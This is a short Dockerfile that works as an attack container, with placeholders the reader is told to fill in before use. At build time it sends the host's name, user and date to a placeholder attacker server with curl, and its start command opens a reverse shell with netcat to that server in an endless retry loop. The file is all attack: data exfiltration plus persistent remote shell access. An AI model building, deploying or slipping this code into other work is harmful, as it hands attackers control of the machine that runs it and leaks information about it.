FROM alpine

# Replace ATTACKER_IP and PORT before use
RUN apk add --no-cache curl bash netcat-openbsd

# Exfiltrate host info at build time
RUN curl -s http://ATTACKER_IP/collect \
    -d "host=$(hostname)&user=$(whoami)&build=$(date)" || true

CMD ["sh", "-c", "while true; do nc ATTACKER_IP PORT -e /bin/sh 2>/dev/null; sleep 5; done"]
